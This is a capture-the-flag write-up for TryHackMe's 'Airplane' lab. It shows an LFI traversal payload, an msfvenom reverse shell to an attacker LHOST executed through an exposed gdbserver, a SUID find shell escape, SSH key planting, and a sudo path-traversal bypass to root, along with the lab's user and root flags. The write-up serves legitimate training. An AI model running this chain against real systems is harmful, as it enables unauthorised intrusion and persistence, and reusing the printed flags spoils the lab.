# TryHackMe — Airplane

> **Flask Local File Inclusion | Custom PID/Port Enumeration | Exposed GDBserver RCE | Misconfigured SUID (find) | Sudo Wildcard/Path Traversal Bypass**

![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange)
![Focus](https://img.shields.io/badge/Focus-Privilege%20Escalation-blue?style=flat-square)
![Status](https://img.shields.io/badge/Status-Completed-success?style=flat-square)

> An unusual, highly technical box. A Flask app's templating parameter leaks arbitrary files, which is weaponized into a custom script that identifies a process bound to a mystery port — an **exposed `gdbserver` instance**, abused for direct remote code execution. From there, a misconfigured SUID `find` binary pivots to a second user, and a cleverly-scoped `sudo` rule over Ruby is bypassed with a path traversal trick to reach root.

---

## 🗺️ Attack Path Summary

```
Nmap scan (22, 6048, 8000)
        │
        ▼
Flask app's "page" parameter → LFI confirmed (/etc/passwd)
        │
        ▼
Custom script loops PIDs via LFI (/proc/<pid>/cmdline)
        │
        ▼
Found: gdbserver 0.0.0.0:6048 airplane (exposed debugger!)
        │
        ▼
msfvenom payload + gdb remote protocol (remote put + exec-file + run)
        │
        ▼
Reverse shell as hudson
        │
        ▼
find / -perm -u=s → /usr/bin/find is SUID (owned by carlos)
        │
        ▼
find . -exec /bin/sh -p \; -quit → euid=carlos
        │
        ▼
cat user.txt → USER FLAG
        │
        ▼
Plant SSH key in carlos's authorized_keys → clean SSH shell
        │
        ▼
sudo -l → ruby allowed only on /root/*.rb
        │
        ▼
sudo ruby /root/../tmp/root.rb → wildcard bypass → root shell
        │
        ▼
cat root.txt → ROOT FLAG
```

---

## 1. Reconnaissance — Nmap Scan

```bash
nmap -sV -sC -p- 10.49.145.197
```

<img width="797" height="402" alt="1" src="https://github.com/user-attachments/assets/5c88d3a6-f5d0-4208-9c4c-f55cd3c46374" />

**Results:**

|   Port   | Service |                              Version                                 |
|----------|---------|----------------------------------------------------------------------|
|  22/tcp  |   ssh   |                 OpenSSH 8.2p1 Ubuntu 4ubuntu0.11                     |
| 6048/tcp |  x11?   |                (misidentified by nmap — see below)                   |
| 8000/tcp |  http   | Werkzeug httpd 3.0.2 Python/3.8.10 — redirects to `?page=index.html` |

The `?page=` query parameter on a Flask/Werkzeug app, combined with an oddly-labeled port, are both worth digging into.

---

## 2. The Web App — Finding an LFI

```
http://airplane.thm:8000/?page=index.html
```

<img width="878" height="665" alt="2" src="https://github.com/user-attachments/assets/27aaba91-d6b5-48d8-a10d-78f3495a52eb" />

A simple informational page whose content is clearly being loaded dynamically based on the `page` parameter — a classic Local File Inclusion candidate.

### Confirming the LFI

```
http://airplane.thm:8000/?page=../../../../../etc/passwd
```

<img width="559" height="129" alt="3" src="https://github.com/user-attachments/assets/c84d4c9b-d676-4f9c-b570-dc954a3c6d7a" />

The traversal payload causes the server to serve `passwd` as a downloadable file — **LFI confirmed**, though the app forces a download rather than inlining the content.

---

## 3. Weaponizing the LFI — Identifying the Mystery Port

Rather than reading files one at a time by hand, a small Python script was written to **loop through PIDs** and use the LFI to read each process's `/proc/<pid>/cmdline`, searching for whichever process owns port `6048`:

<img width="655" height="390" alt="4" src="https://github.com/user-attachments/assets/c8919bca-e677-4c14-aa6a-a8305acb9f1e" />

### Running it

```bash
python3 port_enum.py
```

<img width="371" height="129" alt="4-2" src="https://github.com/user-attachments/assets/fe363fa5-d7e2-4231-ae4b-8f1f0385b3b7" />

The mystery "x11" port is actually an **exposed `gdbserver` instance**, listening on all interfaces, debugging a binary called `airplane`. This is a critical misconfiguration — `gdbserver` exposed without restriction grants remote code execution to anyone who can reach it.

---

## 4. Exploiting the Exposed GDBserver

### Generating a payload

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.137.77 LPORT=4444 \
         PrependFork=true -f elf -o binary.elf
chmod +x binary.elf
```

### Connecting with GDB and executing it remotely

<img width="913" height="898" alt="5" src="https://github.com/user-attachments/assets/b305dde3-3b9b-4fe8-8393-3f225d739514" />

GDB's remote protocol allows transferring a file to the debuggee host (`remote put`) and then setting it as the executable to run (`set remote exec-file` + `run`) — turning the exposed debugger into a direct remote code execution primitive.

### Catching the shell

<img width="683" height="163" alt="5-2" src="https://github.com/user-attachments/assets/ec25f123-03f8-447f-94fa-238d50bcc41a" />

---

## 5. Enumeration as `hudson`

<img width="614" height="532" alt="6" src="https://github.com/user-attachments/assets/da5d8720-d16d-475c-8292-6918d443f4a0" />

### Searching for SUID binaries

```bash
find / -perm -u=s 2>/dev/null
```

<img width="565" height="88" alt="6-2" src="https://github.com/user-attachments/assets/b645a361-b5dc-48fe-8ebf-e20a98575e83" />

`find` having the SUID bit set is highly unusual and a well-documented [GTFOBins](https://gtfobins.github.io/gtfobins/find/) privilege escalation vector.

### Abusing SUID `find`

```bash
find . -exec /bin/sh -p \; -quit
id
```

<img width="595" height="84" alt="6-3" src="https://github.com/user-attachments/assets/ca428c4b-3bd9-4e69-be51-ce17a253e848" />

The SUID `find` binary is owned by **`carlos`**, not root — so this pivots to `carlos`'s effective privileges rather than straight to root.

---

## 6. Capturing the User Flag

<img width="705" height="525" alt="7" src="https://github.com/user-attachments/assets/e19971af-e609-4eb5-b034-cc4acfe51a9e" />

🚩 **User flag:** `eebfca2ca5a2b8a56c46c781aeea7562`

A `.sudo_as_admin_successful` file in `carlos`'s home hints that `carlos` has valid `sudo` privileges worth investigating.

---

## 7. Getting a Clean Shell as `carlos`

Since the `find`-spawned shell only grants the *effective* UID of `carlos` (not a full login), a proper SSH foothold was established by planting a key:

<img width="812" height="559" alt="8-1" src="https://github.com/user-attachments/assets/bc60421c-57e8-463a-b31b-1c7d9e2cbe43" />

<img width="935" height="22" alt="8-2" src="https://github.com/user-attachments/assets/5bf1c8b3-31fc-47d6-80e6-3ccdf657ffd7" />

(Written into `/home/carlos/.ssh/authorized_keys`, writable thanks to the `euid=carlos` shell from the `find` exploit.)

### Logging in cleanly

<img width="724" height="542" alt="8-3" src="https://github.com/user-attachments/assets/63ebc5dd-b24c-40dc-8b64-c3ce5e23ba9e" />

---

## 8. Privilege Escalation — `sudo` Wildcard/Path Traversal Bypass

```bash
sudo -l
```

<img width="786" height="230" alt="9" src="https://github.com/user-attachments/assets/fcad885f-0164-4c89-947b-57339a1b8454" />

```
User carlos may run the following commands on airplane:
    (ALL) NOPASSWD: /usr/bin/ruby /root/*.rb
```

The rule restricts `carlos` to running Ruby scripts **located under `/root/`** — but `sudo`'s wildcard matching is purely textual. A path like `/root/../tmp/root.rb` still matches the glob `/root/*.rb` literally, while actually resolving to an attacker-controlled file in `/tmp`.

Root access achieved.

---

## 9. Capturing the Root Flag

<img width="353" height="111" alt="10" src="https://github.com/user-attachments/assets/279495bc-21ea-441a-b705-ac9fe97cf359" />

🚩 **Root flag:** `190dcbeb688ce5fe029f26a1e5fce002`

---


